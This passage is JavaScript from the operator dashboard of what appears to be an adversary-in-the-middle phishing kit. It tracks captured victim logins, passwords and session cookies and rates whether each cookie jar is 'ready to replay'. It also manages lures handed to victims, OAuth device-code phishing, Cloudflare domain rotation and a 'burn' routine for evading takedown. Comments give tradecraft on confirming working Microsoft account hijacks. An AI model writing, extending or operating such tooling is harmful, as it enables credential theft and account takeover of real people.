    globe:'<circle cx="12" cy="12" r="9"/><path d="M3 12h18"/><path d="M12 3c3 3.6 3 14.4 0 18-3-3.6-3-14.4 0-18z"/>',
    cookie:'<circle cx="12" cy="12" r="9"/><circle cx="9" cy="10" r="1" fill="currentColor"/><circle cx="14" cy="13.5" r="1" fill="currentColor"/><circle cx="10" cy="15.5" r="1" fill="currentColor"/>',
    key:'<circle cx="8" cy="14.5" r="4.2"/><path d="M11 11.5l7-7 2.2 2.2-2 2 1.8 1.8-2 2-1.8-1.8"/>',
    download:'<path d="M12 4v11"/><path d="M7 10.5l5 5 5-5"/><path d="M5 20h14"/>',
    terminal:'<rect x="3" y="4" width="18" height="16" rx="3"/><path d="M7.5 9.5l2.5 2.5-2.5 2.5"/><line x1="13" y1="15" x2="16.5" y2="15"/>',
    braces:'<path d="M8.5 4C6.5 4 6.6 7 6.6 8s.2 4-2.1 4c2.3 0 2.1 3 2.1 4s.1 4 1.9 4"/><path d="M15.5 4c2 0 1.9 3 1.9 4s.2 4 2.1 4c-2.3 0-2.1 3-2.1 4s-.1 4-1.9 4"/>',
    trash:'<path d="M4 7h16"/><path d="M9.5 7V4.8h5V7"/><path d="M6 7l1 13h10l1-13"/>',
    bolt:'<path d="M13 2.5L4.5 13.5H11l-1 8 8.5-11H12z"/>',
    sun:'<circle cx="12" cy="12" r="4"/><path d="M12 2.5v2M12 19.5v2M2.5 12h2M19.5 12h2M5.2 5.2l1.4 1.4M17.4 17.4l1.4 1.4M5.2 18.8l1.4-1.4M17.4 6.6l1.4-1.4"/>',
    moon:'<path d="M20.5 14.5A8.5 8.5 0 019.5 3.5a8.5 8.5 0 1011 11z"/>',
    user:'<circle cx="12" cy="8" r="3.6"/><path d="M5 20a7 7 0 0114 0"/>',
    clock:'<circle cx="12" cy="12" r="9"/><path d="M12 7v5.2l3.2 2"/>',
    filter:'<path d="M4 5h16l-6.2 7.2V19L10 17v-4.8z"/>',
    wifi:'<path d="M4.5 10a12 12 0 0115 0"/><path d="M7.5 13.2a7.6 7.6 0 019 0"/><circle cx="12" cy="17" r="1.4" fill="currentColor"/>',
    layers:'<path d="M12 3l9 5-9 5-9-5z"/><path d="M3.5 12.5L12 17l8.5-4.5"/>',
    chart:'<path d="M4 20V5"/><path d="M4 20h16"/><rect x="7" y="12" width="3" height="5" rx="1"/><rect x="12" y="8" width="3" height="9" rx="1"/><rect x="17" y="10.5" width="3" height="6.5" rx="1"/>',
    mail:'<rect x="3" y="5" width="18" height="14" rx="3"/><path d="M4.5 7.5l7.5 5.5 7.5-5.5"/>',
    send:'<path d="M22 2 11 13"/><path d="M22 2 15 22l-4-9-9-4z"/>',
    inbox:'<path d="M4 4h16v16H4z"/><path d="M4 13h4l1.5 3h5L16 13h4"/>',
    menu:'<line x1="4" y1="7" x2="20" y2="7"/><line x1="4" y1="12" x2="20" y2="12"/><line x1="4" y1="17" x2="20" y2="17"/>',
    window:'<rect x="3" y="4" width="18" height="16" rx="2.5"/><path d="M3 9h18"/><circle cx="6.2" cy="6.5" r="0.9" fill="currentColor" stroke="none"/><circle cx="9" cy="6.5" r="0.9" fill="currentColor" stroke="none"/>'
  };
  function ic(n, s) { return '<svg class="i" viewBox="0 0 24 24" width="' + (s || 18) + '" height="' + (s || 18) + '" fill="none" stroke="currentColor" stroke-width="1.75" stroke-linecap="round" stroke-linejoin="round">' + (P[n] || '') + '</svg>'; }

  // ---------------------------------------------------------------- utils
  var $ = function (s, r) { return (r || document).querySelector(s); };
  var $$ = function (s, r) { return Array.prototype.slice.call((r || document).querySelectorAll(s)); };
  function escx(s) { return String(s == null ? '' : s).replace(/[&<>"]/g, function (c) { return { '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;' }[c]; }); }
  function b64(s) { try { return btoa(unescape(encodeURIComponent(s))); } catch (e) { return btoa(s); } }
  function rel(ms) { if (!ms) return '—'; var d = Date.now() - Number(ms); if (d < 0) d = 0; var s = Math.round(d / 1000); if (s < 60) return s + 's'; var m = Math.round(s / 60); if (m < 60) return m + 'm'; var h = Math.round(m / 60); if (h < 48) return h + 'h'; return Math.round(h / 24) + 'd'; }
  // Ages churn far less than the tick: anything under 15s reads "just now".
  function relAgo(ms) { if (!ms) return '—'; var d = Date.now() - Number(ms); if (d < 15000) return 'just now'; return rel(ms) + ' ago'; }
  // A seen-cell that the tick can refresh in place without rebuilding the table.
  function ageSpan(ms, cls) { return '<span class="' + (cls || '') + '" data-age="' + Number(ms || 0) + '">' + relAgo(ms) + '</span>'; }
  function paintAges() {
    $$('[data-age]').forEach(function (el) { var ms = Number(el.getAttribute('data-age')); var t = relAgo(ms); if (el.textContent !== t) el.textContent = t; });
  }
  // Future-pointing sibling of rel(): "expires in 3h", "expired".
  function relFuture(ms) { if (!ms) return ''; var d = Number(ms) - Date.now(); if (d <= 0) return 'expired'; var s = Math.round(d / 1000); if (s < 90) return s + 's'; var m = Math.round(s / 60); if (m < 90) return m + 'm'; var h = Math.round(m / 60); if (h < 48) return h + 'h'; return Math.round(h / 24) + 'd'; }
  // When a captured cookie dies. Max-Age is relative to the snapshot, Expires is
  // absolute; no lifetime means a session cookie (a replay plants one anyway).
  function cookieExpiry(c, base) { if (!c) return null; if (c.maxAge != null && Number(c.maxAge) > 0) return Number(base || Date.now()) + Number(c.maxAge) * 1000; if (c.expires) return Number(c.expires); return null; }
  function expiryChip(c, base) {
    var ms = cookieExpiry(c, base);
    if (!ms) return '<span class="badge dim" title="no expiry captured - a replay plants one">session cookie</span>';
    var left = ms - Date.now();
    var cls = left <= 0 ? 'bad' : (left < 3600 * 1000 ? 'warn' : 'ok');
    return '<span class="badge ' + cls + '">' + (left <= 0 ? 'expired' : 'expires in ' + relFuture(ms)) + '</span>';
  }
  // Why does this row exist? A login (creds), cookies only (silent auth / jar),
  // or plain traffic. Gives the list an explicit answer instead of "unknown row".
  function sessionSource(s) {
    // A captured password is not a login: MSA consumer accounts can still be
    // sitting on an "account locked" page or the identity-confirm step. Only a
    // sign-in cookie means the jar actually opens something.
    if (s.status === 'failed') return '<span class="badge bad" title="the provider rejected the sign-in after the password step - open the row for the eid">rejected</span>';
    if (s.hasCreds && s.ready) return '<span class="badge ok" title="credentials submitted and a sign-in cookie captured">login</span>';
    if (s.stalled) return '<span class="badge bad" title="credentials captured but the sign-in stalled well past a normal pause - check the request log for the failing hop">stalled</span>';
    if (s.hasCreds) return '<span class="badge warn" title="credentials captured, but no sign-in cookie yet - a replay would only reach the login page">creds</span>';
    if (s.ready) return '<span class="badge warn" title="cookies landed without a credential submit - typically silent auth">cookies</span>';
    return '<span class="badge dim" title="no login and no sign-in cookie yet">traffic</span>';
  }
  // Victim-side last touch. Never last_seen alone: keepalive bumps that for every
  // session and made them all read "just now".
  function seenOf(s) { return Number(s.last_activity || 0) || Number(s.first_seen || 0) || Number(s.last_seen || 0); }
  function fmtDur(sec) { sec = Math.max(0, Math.round(Number(sec) || 0)); var m = Math.floor(sec / 60), s = sec % 60; var h = Math.floor(m / 60); m = m % 60; return (h ? h + ':' : '') + (h ? String(m).padStart(2, '0') : m) + ':' + String(s).padStart(2, '0'); }
  function clock(ms) { if (!ms) return '—'; try { return new Date(Number(ms)).toISOString().replace('T', ' ').slice(0, 19); } catch (e) { return '—'; } }
  function up() { var s = Math.round((Date.now() - BOOT.startedAt) / 1000); var d = Math.floor(s / 86400), h = Math.floor((s % 86400) / 3600), m = Math.floor((s % 3600) / 60); return (d ? d + 'd ' : '') + h + 'h ' + m + 'm'; }
  function hue(str) { var h = 0; for (var i = 0; i < String(str).length; i++) h = (h * 31 + String(str).charCodeAt(i)) % 360; return h; }
  function avatar(name, cls) { var t = String(name || '?').replace(/[^A-Za-z0-9]/g, '').slice(0, 2).toUpperCase() || '?'; var h = hue(name || t); return '<div class="' + (cls || 'avatar-sm') + '" style="background:linear-gradient(140deg,hsl(' + h + ' 70% 58%),hsl(' + ((h + 40) % 360) + ' 70% 48%))">' + escx(t) + '</div>'; }
  function animate(el, to) { if (!el || !isFinite(to)) return; var from = Number(String(el.textContent).replace(/[^0-9]/g, '')) || 0; if (from === to) { return; } var t0 = performance.now(), dur = 420; function step(t) { var k = Math.min(1, (t - t0) / dur); var e = 1 - Math.pow(1 - k, 3); el.textContent = Math.round(from + (to - from) * e); if (k < 1) requestAnimationFrame(step); else el.textContent = to; } requestAnimationFrame(step); }

  var toastsEl = $('#toasts');
  function toast(msg, kind, sub) {
    var el = document.createElement('div'); el.className = 'toast ' + (kind || '');
    var iconName = kind === 'bad' ? 'x' : kind === 'warn' ? 'shield' : kind === 'ok' ? 'check' : 'bolt';
    el.innerHTML = '<div class="ic">' + ic(iconName, 16) + '</div><div class="msg"><b>' + escx(msg) + '</b>' + (sub ? '<span>' + escx(sub) + '</span>' : '') + '</div>';
    toastsEl.appendChild(el);
    setTimeout(function () { el.style.transition = 'opacity .3s,transform .3s'; el.style.opacity = '0'; el.style.transform = 'translateX(16px)'; setTimeout(function () { el.remove(); }, 320); }, 4200);
  }
  // Copy a synchronous selection first. "Copy live link" has to await the mint
  // before it knows the URL, and Firefox drops the transient user activation
  // across that await, so navigator.clipboard.writeText rejects there and the
  // link was never copied. A real selection + execCommand still works after it.
  // If both legs fail, show the link in a modal so it can be selected by hand.
  function legacyCopy(text) {
    var t = document.createElement('textarea');
    t.value = text;
    t.setAttribute('readonly', '');
    t.style.position = 'fixed';
    t.style.top = '-1000px';
    t.style.opacity = '0';
    document.body.appendChild(t);
    var ok = false;
    try { t.select(); t.setSelectionRange(0, text.length); ok = document.execCommand('copy'); } catch (e) { ok = false; }
    document.body.removeChild(t);
    return ok;
  }
  function copy(text, label) {
    if (legacyCopy(text)) { toast((label || 'Copied'), 'ok'); return true; }
    if (navigator.clipboard && navigator.clipboard.writeText) {
      navigator.clipboard.writeText(text).then(
        function () { toast((label || 'Copied'), 'ok'); },
        function () { copyModal(text); }
      );
      return true;
    }
    copyModal(text);
    return false;
  }
  function copyModal(text) {
    modal('<h3>Copy the link</h3><div class="desc">The browser blocked the clipboard in this tab. The link is selected below - press Ctrl+C (Cmd+C).</div>'
      + '<textarea id="copyFallback" spellcheck="false" readonly style="width:100%;height:96px;margin:12px 0;font-family:var(--mono,monospace);font-size:12px">' + escx(text) + '</textarea>'
      + '<div class="row"><button class="btn ghost" data-close>Close</button></div>');
    var el = $('#copyFallback');
    if (el) { el.focus(); el.select(); }
  }
  // A failed call while the engine is down comes back as Cloudflare's error page
  // ("cloudacmportal.com | 521: Web server is down" in its title tag). Pasting
  // the whole document into a drawer line buried the point; keep the title.
  function errText(body, status) {
    var s = String(body || '').trim();
    if (/^<[a-z!\/]/i.test(s)) {
      var ti = /<title[^>]*>([\\s\\S]*?)<\\/title>/i.exec(s);
      var h1 = /<h1[^>]*>([\\s\\S]*?)<\\/h1>/i.exec(s);
      var p = /<p[^>]*>([\\s\\S]*?)<\\/p>/i.exec(s);
      var pick = (ti && ti[1]) || '';
      var extra = (h1 && h1[1]) || (p && p[1]) || '';
      if (extra && pick.toLowerCase().indexOf(extra.toLowerCase()) === -1) pick += ' - ' + extra;
      s = pick.replace(/<[^>]+>/g, ' ').replace(/[\\s]+/g, ' ').trim();
      if (!s) s = 'HTTP ' + status;
    }
    return s.length > 220 ? s.slice(0, 220) + '...' : s;
  }
  function authHeader() { try { var a = localStorage.getItem('sable_auth'); return a ? { Authorization: 'Basic ' + a } : {}; } catch (e) { return {}; } }
  // If a tab was opened as https://user:pass@host/ the document URL carries
  // credentials and fetch() refuses relative URLs against it. Remember them so
  // api() can send an explicit header (and api() resolves against location.origin).
  try { var _um = /^[a-z]+:\\/\\/([^/?#@]+)@/i.exec(location.href); if (_um && !localStorage.getItem('sable_auth')) localStorage.setItem('sable_auth', b64(decodeURIComponent(_um[1]))); } catch (e) { /* */ }
  async function api(p, opt) {
    opt = opt || {};
    opt.headers = Object.assign({}, opt.headers || {}, authHeader());
    var r = await fetch(new URL(p, location.origin).href, opt);
    var ct = r.headers.get('content-type') || '';
    if (r.status === 401) {
      // The tab is polling with stale credentials (the password was changed
      // elsewhere, or a link carried them once). Drop the copy and reload: the
      // browser then uses / re-prompts for its own Basic credentials instead of
      // failing every request forever.
      try { localStorage.removeItem('sable_auth'); } catch (e) { /* */ }
      if (!window.__sableReauth) {
        window.__sableReauth = 1;
        setTimeout(function () { try { location.reload(); } catch (e) { /* */ } }, 60);
      }
    }
    if (!r.ok) { var t = await r.text(); throw new Error(errText(t, r.status) || ('HTTP ' + r.status)); }
    return ct.indexOf('json') >= 0 ? r.json() : r.text();
  }

  // ---------------------------------------------------------------- state
  var NAV = [
    { id: 'overview', grp: 'Monitor', label: 'Overview', icon: 'overview', sub: 'Fleet at a glance' },
    { id: 'sessions', grp: 'Monitor', label: 'Sessions', icon: 'sessions', sub: 'Captured logins and cookie jars' },
    { id: 'lures', grp: 'Deliver', label: 'Lures', icon: 'lures', sub: 'Victim links you hand out' },
    { id: 'gateways', grp: 'Deliver', label: 'Gateways', icon: 'globe', sub: 'Landing pages that hand off to the lure' },
    { id: 'live', grp: 'Deliver', label: 'Live viewers', icon: 'live', sub: 'AUTO-LIVE replay queue' },
    { id: 'devicecode', grp: 'Deliver', label: 'Device code', icon: 'device', sub: 'OAuth device-flow sessions' },
    { id: 'domains', grp: 'Operate', label: 'Domains', icon: 'globe', sub: 'Cloudflare zones: health, rotate, remove' },
    { id: 'burn', grp: 'Operate', label: 'Burn', icon: 'bolt', sub: 'Revoke lures, drain, rotate the apex' },
    { id: 'logs', grp: 'Operate', label: 'Request log', icon: 'logs', sub: 'Proxied traffic, newest first' },
    { id: 'system', grp: 'Operate', label: 'System', icon: 'system', sub: 'Engine, certs and credentials' }
  ];
  var S = {
    view: (location.hash || '#/overview').slice(2) || 'overview',
    sessions: [], lures: [], logs: [], certs: [], phishlets: { loaded: [] }, dc: null, status: null, claims: [],
    domains: null, rmZone: '', burn: null, sel: new Set(), expand: new Set(), gateways: [], templates: [],
    builtins: [], builtinsReady: false,
    f: { q: '', phishlet: '', ready: false, creds: false, noise: false, sort: 'last_seen' },
    paused: localStorage.getItem('sable_pause') === '1',
    autoplay: localStorage.getItem('autoplay') === '1',
    viewer: new URLSearchParams(location.search).get('viewer') || localStorage.getItem('sable_viewer') || '',
    drawer: null, tab: 'overview', tg: { chatId: (BOOT && BOOT.telegram && BOOT.telegram.chatId) || '', token: (BOOT && BOOT.telegram && BOOT.telegram.token) || '', source: (BOOT && BOOT.telegram && BOOT.telegram.source) || 'none' }
  };
  if (!S.viewer) S.viewer = 'op-' + Math.random().toString(36).slice(2, 6);
  localStorage.setItem('sable_viewer', S.viewer);

  (function theme(init) {
    var t = localStorage.getItem('sable_theme') || 'dark';
    if (init) { document.documentElement.setAttribute('data-theme', t); return; }
  })(true);
  function setTheme(t) {
    document.documentElement.setAttribute('data-theme', t);
    localStorage.setItem('sable_theme', t);
    var lab = $('#themeLabel'); if (lab) lab.textContent = t === 'light' ? 'Light' : 'Dark';
    var ti = $('#themeIcon'); if (ti) ti.innerHTML = ic(t === 'light' ? 'sun' : 'moon', 16);
  }

  // ---------------------------------------------------------------- chrome
  var chromeSig = '', lastSig = '', lastView = '';
  function renderChrome() {
    var ready = S.sessions.filter(function (s) { return s.ready; }).length;
    var st = S.status || {};
    var cs = 'v' + S.view + '|s' + S.sessions.length + '|r' + ready + '|l' + S.lures.length + '|p' + (S.paused ? 1 : 0) + '|e' + (st.started ? 1 : 0) + (st.httpsPort || '') + '|d' + (st.dbKind || '') + '|b' + (S.burn && S.burn.active ? 1 : 0);
    if (cs === chromeSig && $('#nav').children.length) return;
    chromeSig = cs;
    var lastGrp = '';
    $('#nav').innerHTML = NAV.map(function (n) {
      var cnt = n.id === 'sessions' ? S.sessions.length : n.id === 'lures' ? S.lures.length : 0;
      var head = '';
      if (n.grp !== lastGrp) { head = '<div class="nav-label">' + escx(n.grp) + '</div>'; lastGrp = n.grp; }
      return head + '<a href="#/' + n.id + '" data-nav="' + n.id + '" class="' + (S.view === n.id ? 'active' : '') + '">' + ic(n.icon, 17) + '<span>' + n.label + '</span>' + (cnt ? '<span class="n">' + cnt + '</span>' : '') + '</a>';
    }).join('');
    var eng = $('#pillEngine');
    if (!st.started) { eng.className = 'pill warn'; eng.innerHTML = 'engine down'; }
    else if (BOOT.paused) { eng.className = 'pill warn'; eng.innerHTML = 'paused - visitors held'; }
    else { eng.className = 'pill ok'; eng.innerHTML = '<span class="live-dot"></span>listening :' + st.httpsPort; }
    $('#pillReady').className = 'pill' + (ready ? ' ok' : '');
    $('#pillReady').textContent = ready + ' ready';
    var pb = $('#pillBurn');
    if (pb) {
      if (S.burn && S.burn.active) {
        pb.style.display = '';
        pb.className = 'pill ' + (S.burn.safe ? 'bad' : 'warn');
        pb.textContent = S.burn.safe ? 'BURN · safe' : 'BURN ' + fmtDur(S.burn.secondsLeft);
      } else { pb.style.display = 'none'; }
    }
    $('#footInfo').innerHTML = 'uptime <b>' + up() + '</b>' + (st.dbKind ? ' · db ' + escx(st.dbKind) : '');
    $('#pauseBtn').className = 'iconbtn' + (S.paused ? ' on' : '');
    $('#pauseBtn').innerHTML = '<span class="ic">' + ic(S.paused ? 'play' : 'pause', 16) + '</span>';
    var av = $('#avatarBtn'); if (av) av.textContent = (BOOT.adminUser || 'admin').slice(0, 2).toUpperCase();
  }

  // Compact digest of everything a view renders, so a tick that changes nothing
  // does not rebuild the DOM (which flickered and replayed the entrance anim).
  function sig() {
    var a = S.view + '|' + S.f.q + '|' + S.f.phishlet + '|' + S.f.ready + S.f.creds + S.f.noise + '|' + S.f.sort;
    a += '|p' + (BOOT.paused ? 1 : 0);
    // Replay target changes the row markup (Live vs Real), so it belongs in the
    // digest or a mode switch repaints nothing until the next capture.
    a += '|m' + (BOOT.sbMode || '');
    a += '|S' + S.sessions.length + '.' + S.sessions.reduce(function (n, s) { return n + (s.first_seen || 0) + (s.cookie_count || 0) * 31 + (s.ready ? 1 : 0) + (s.hasCreds ? 2 : 0) + (s.replayed ? 4 : 0) + (s.user || '').length + (s.name || '').length; }, 0);
    a += '|L' + S.lures.length + '.' + ((S.lures[0] && S.lures[0].token) || '');
    a += '|G' + ((S.logs[0] && S.logs[0].id) || '') + '.' + S.logs.length;
    a += '|C' + S.certs.length + '.' + ((S.certs[0] && S.certs[0].daysLeft) || '');
    a += '|P' + (S.phishlets.loaded || []).length + '|Q' + S.claims.length;
    a += '|W' + (S.gateways || []).length + '.' + ((S.gateways[0] && S.gateways[0].host) || '') + '|T' + (S.templates || []).length;
    a += '|Z' + (S.domains ? (S.domains.zones || []).length + (S.domains.error || '') : 'x');
    a += '|B' + (S.burn ? (S.burn.active ? 'A' + Math.ceil((S.burn.secondsLeft || 0) / 4) + '.' + S.burn.revoked + '.' + S.burn.ready + '.' + S.burn.inFlight : 'off') : 'x');
    a += '|D' + JSON.stringify(S.dc || null).length;
    return a;
  }
  // Preserve scroll across an innerHTML swap (the log feed otherwise jumped to
  // the top on every 4s refresh).
  function snapScroll() { var m = {}; $$('[data-keep]').forEach(function (el) { var k = el.getAttribute('data-keep'); (m[k] = m[k] || []).push(el.scrollTop); }); return m; }
  function restoreScroll(m) { var idx = {}; $$('[data-keep]').forEach(function (el) { var k = el.getAttribute('data-keep'); idx[k] = idx[k] || 0; var v = (m[k] || [])[idx[k]++]; if (v != null) el.scrollTop = v; }); }
  function htmlFor(v) { return v === 'overview' ? viewOverview() : v === 'sessions' ? viewSessions() : v === 'lures' ? viewLures() : v === 'gateways' ? viewGateways() : v === 'live' ? viewLive() : v === 'devicecode' ? viewDevicecode() : v === 'domains' ? viewDomains() : v === 'burn' ? viewBurn() : v === 'logs' ? viewLogs() : viewSystem(); }

  function render(force) {
    S.view = (location.hash || '#/overview').slice(2) || 'overview';
    var meta = NAV.filter(function (n) { return n.id === S.view; })[0] || NAV[0];
    $('#viewTitle').textContent = meta.label; $('#viewSub').textContent = meta.sub;
    paintMode();
    renderChrome();
    var s = sig();
    if (!force && s === lastSig) return;
    var v = S.view, keep = snapScroll();
    lastSig = s;
    $('#view').innerHTML = htmlFor(v);
    if (v !== lastView) { var view = $('#view'); view.style.animation = 'none'; void view.offsetWidth; view.style.animation = ''; lastView = v; }
    restoreScroll(keep);
    $$('[data-count]').forEach(function (el) { animate(el, Number(el.getAttribute('data-count'))); });
    if (v === 'live') renderClaims();
    if (v === 'sessions') paintBulk();
    if (v === 'gateways' && (!S.gateways.length || !S.templates.length)) { Promise.all([refreshGateways(), refreshTemplates()]).then(function () { if (S.view === 'gateways') repaint(); }); }
    if (v === 'domains' && S.domains === null) loadDomains().then(function () { if (S.view === 'domains') repaint(); });
    if (v === 'burn') refreshBurn().then(function () { if (S.view === 'burn') repaint(); });
    if (v === 'logs') refreshLogs().then(function () { if (S.view === 'logs') repaint(); });
    if (v === 'devicecode') refreshDc().then(function () { if (S.view === 'devicecode') repaint(); });
  }
  function repaint(force) {
    var s = sig(); if (!force && s === lastSig) return;
    var v = S.view, keep = snapScroll();
    lastSig = s;
    $('#view').innerHTML = htmlFor(v);
    restoreScroll(keep);
    $$('[data-count]').forEach(function (el) { animate(el, Number(el.getAttribute('data-count'))); });
    if (v === 'live') renderClaims();
  }

  // ---------------------------------------------------------------- views
  function kpi(icon, lab, val, cls, sub) {
    return '<div class="card kpi"><div class="top"><div class="lab">' + lab + '</div><div class="ic ' + (cls || '') + '">' + ic(icon, 17) + '</div></div><div class="val"' + (typeof val === 'number' ? ' data-count="' + val + '"' : '') + '>' + val + (sub || '') + '</div></div>';
  }

  function filtered() {
    var q = S.f.q.toLowerCase().trim();
    // Double backslash: this runs inside the page template literal, where a
    // lone backslash-s cooks down to the letter s and the split runs on "s".
    var toks = q ? q.split(/[\\s]+/).filter(Boolean) : [];
    var out = S.sessions.filter(function (s) {
      if (!S.f.noise && s.noise) return false;
      if (S.f.phishlet && s.phishlet !== S.f.phishlet) return false;
      if (S.f.ready && !s.ready) return false;
      if (S.f.creds && !s.hasCreds) return false;
      if (!toks.length) return true;
      // Every word must appear, so "donna carver" works as a name and extra
      // words narrow instead of failing the whole query.
      var hay = ((s.user || '') + ' ' + (s.name || '') + ' ' + s.host + ' ' + s.ip + ' ' + s.id + ' ' + s.ua).toLowerCase();
      return toks.every(function (t) { return hay.indexOf(t) >= 0; });
    });
    out.sort(function (a, b) {
      var k = S.f.sort === 'last_seen' ? 'seen' : S.f.sort;
      var av = k === 'seen' ? seenOf(a) : (a[k] || 0);
      var bv = k === 'seen' ? seenOf(b) : (b[k] || 0);
      return bv - av;
    });
    return out;
  }

  function viewOverview() {
    var list = S.sessions.filter(function (s) { return !s.noise; });
    var groups = groupSessions(list).sort(function (a, b) { return (b.sortKey || 0) - (a.sortKey || 0); });
    var ready = groups.filter(function (g) { return g.items.some(function (s) { return s.ready; }); });
    var logins = groups.filter(function (g) { return g.items.some(function (s) { return s.hasCreds; }); });
    var junk = S.sessions.length - list.length;
    var recent = groups.slice(0, 8);
    var activity = S.logs.filter(function (r) { return !/^admin\./i.test(String(r.host || '')) && r.note !== 'keepalive' && r.note !== 'resync'; }).slice(0, 8);
    return '' +
      '<div class="ovhead">' +
        '<div class="ovhead-l">' + ic('globe', 15) + '<b>' + escx(BOOT.baseDomain || '') + '</b><span class="dim tiny">base domain</span></div>' +
        '<div class="ovhead-r">' +
          '<button class="btn ' + (BOOT.paused ? 'danger' : 'ghost') + ' sm" data-pause-toggle>' + ic(BOOT.paused ? 'play' : 'pause', 14) + (BOOT.paused ? 'Resume' : 'Pause') + '</button>' +
          '<button class="btn ghost sm" data-doctor>' + ic('shield', 14) + 'Domain health</button>' +
          '<button class="btn ghost sm" data-go="domains">' + ic('globe', 14) + 'Domains</button>' +
        '</div>' +
      '</div>' +
      '<div class="grid kpis">' +
        kpi('sessions', 'Captures', groups.length) +
        kpi('live', 'Ready to replay', ready.length, ready.length ? 'ok' : '') +
        kpi('key', 'Logins', logins.length, 'ok') +
        kpi('lures', 'Active lures', S.lures.length) +
        kpi('clock', 'Uptime', up()) +
        (BOOT.domainExpiryDays !== null ? kpi('shield', 'Domain expiry', BOOT.domainExpiryDays + '<small>d</small>', BOOT.domainExpiryDays <= 30 ? 'warn' : '') : '') +
      '</div>' +
      (junk ? '<div class="ovnote tiny dim">' + junk + ' plumbing session(s) hidden as junk — <a href="#/sessions">open sessions</a> and tick <b>Junk</b> to see them.</div>' : '') +
      '<div class="split">' +
        '<section class="panel"><div class="ph">' + ic('sessions', 16) + '<h2>Recent captures</h2><span class="spacer"></span><button class="btn ghost sm" data-go="sessions">View all' + ic('chevron', 14) + '</button></div><div class="pb"><table><tbody>' +
          (recent.length ? recent.map(function (g) {
            var s = g.rep;
            var tags = (s.ready ? '<span class="badge ready">READY</span>' : '') + (s.replayed ? '' : ' <span class="badge">NEW</span>') +
              (g.items.length > 1 ? ' <span class="badge dim" title="' + g.items.length + ' sessions under this capture">×' + g.items.length + '</span>' : '');
            return '<tr class="click" data-sid="' + escx(s.id) + '">' +
              '<td style="width:36px">' + avatar(s.user || s.host || s.ip || s.id, 'avatar-sm') + '</td>' +
              '<td><div>' + (s.user ? '<b>' + escx(s.user) + '</b>' : '<span class="dim">no login</span>') + '</div><div class="tiny dim mono">' + escx(s.host || s.ip || '—') + '</div></td>' +
              '<td>' + sessionSource(s) + ' ' + tags + '</td>' +
              '<td class="dim tiny tnum" style="text-align:right;white-space:nowrap">' + ageSpan(seenOf(s)) + '</td>' +
              '<td style="width:22px" class="dim">' + ic('chevron', 14) + '</td></tr>';
          }).join('') : '<tr><td>' + emptyState('sessions', 'No captures yet', 'Send a victim to <code>https://' + escx(BOOT.baseDomain) + '/?l=…</code>') + '</td></tr>') +
        '</tbody></table></div></section>' +
        '<section class="panel"><div class="ph">' + ic('chart', 16) + '<h2>Activity</h2></div><div class="pb" style="padding:6px 16px 14px">' +
          (activity.length ? '<div style="display:flex;flex-direction:column;gap:2px">' + activity.map(function (r) {
            var cl = r.status >= 500 ? 'bad' : r.status >= 400 ? 'warn' : 'dim';
            return '<div style="display:flex;gap:10px;align-items:center;padding:6px 0;border-bottom:1px solid var(--line)"><span class="badge ' + cl + '">' + escx(r.status) + '</span><span class="mono tiny dim" style="flex:1;overflow:hidden;text-overflow:ellipsis;white-space:nowrap">' + escx(r.host) + escx(String(r.url || '').slice(0, 34)) + '</span><span class="tiny dim">' + ageSpan(r.at) + '</span></div>';
          }).join('') + '</div>' : '<div class="dim tiny">no traffic yet</div>') +
        '</div></section>' +      '</div>';
  }
  function emptyState(icon, title, sub) { return '<div class="empty"><div class="ic">' + ic(icon, 22) + '</div><div><b>' + title + '</b></div><div class="tiny">' + sub + '</div></div>'; }

  // A capture is a stored parent/child relation: the row a victim login created,
  // with the continuation rows (silent auth, token refresh, replay re-bind) nested
  // under it. A row that captures its own credentials is detached by the engine,
  // so two victims on one client do not merge.
  function groupSessions(rows) {
    var byId = {};
    var roots = [];
    rows.forEach(function (s) { byId[s.id] = s; s.children = null; });
    rows.forEach(function (s) {
      var p = s.parent_id && byId[s.parent_id] && s.parent_id !== s.id ? byId[s.parent_id] : null;
      if (p) (p.children = p.children || []).push(s);
      else roots.push(s);
    });
    return roots.map(function (root) {
      var items = [root].concat(root.children || []);
      items.sort(function (a, b) { return (b.last_seen || 0) - (a.last_seen || 0); });
      // The header row is the freshest capture in the chain, not the root: a
      // victim who starts on one account and then completes a work login makes
      // a child, and showing the old root masked the finished login behind its
      // stale stalled/creds badge even while the group sorted to the top.
      // key stays on the root so expand/selection survive new children.
      var rep = items.reduce(function (best, x) { return seenOf(x) > seenOf(best) ? x : best; }, root);
      return { key: root.id, rep: rep, items: items, sortKey: Math.max.apply(null, items.map(function (x) { return Number(S.f.sort === 'last_seen' ? seenOf(x) : (x[S.f.sort] || 0)); })) };
    });
  }
  function sessRow(s, opts) {
    opts = opts || {};
    var tags = (s.ready ? ' <span class="badge ready">READY</span>' : '') + (s.replayed ? '' : ' <span class="badge" title="new session - not replayed yet">NEW</span>');
    return '<tr class="click ' + (opts.child ? 'child ' : '') + (s.ready ? 'ready' : s.hasCreds ? 'creds' : '') + '" data-sid="' + escx(s.id) + '">' +
      '<td><input type="checkbox" data-sel="' + escx(s.id) + '"' + (S.sel.has(s.id) ? ' checked' : '') + '></td>' +
      '<td style="width:36px">' + avatar(s.user || s.host || s.ip || s.id, 'avatar-sm') + '</td>' +
      '<td class="mono"' + (opts.child ? ' style="padding-left:24px"' : '') + '>' + (opts.child ? '<span class="dim">└ </span>' : '') + escx(s.short) + tags + '</td>' +
      '<td class="col-opt">' + escx(s.phishlet) + '</td>' +
      '<td>' + (s.user || s.name ? '<b title="' + escx((s.name ? s.name + ' · ' : '') + (s.user || '')) + '">' + escx(s.name || s.user) + '</b>' + (s.name && s.user ? ' <span class="dim tiny">' + escx(s.user) + '</span>' : '') + (s.pass ? ' <span class="badge ok" title="password captured">pw</span>' : '') : '<span class="dim tiny">no login captured</span>') + '<div class="tiny dim mono">' + escx(s.host || '—') + '</div></td>' +
      '<td class="mono dim col-opt">' + escx(s.ip || '—') + '</td>' +
      '<td class="mono tnum">' + (s.cookie_count || 0) + '</td>' +
      '<td>' + sessionSource(s) + '</td>' +
      '<td class="dim mono tnum">' + ageSpan(seenOf(s)) + '</td>' +
      '<td><div class="actions">' +
        (opts.group && opts.group.items.length > 1 ? '<button class="btn ghost sm" data-expand="' + escx(opts.group.key) + '" title="' + opts.group.items.length + ' sessions in this capture">' + (S.expand.has(opts.group.key) ? '▾' : '▸') + ' ' + opts.group.items.length + '</button>' : '') +
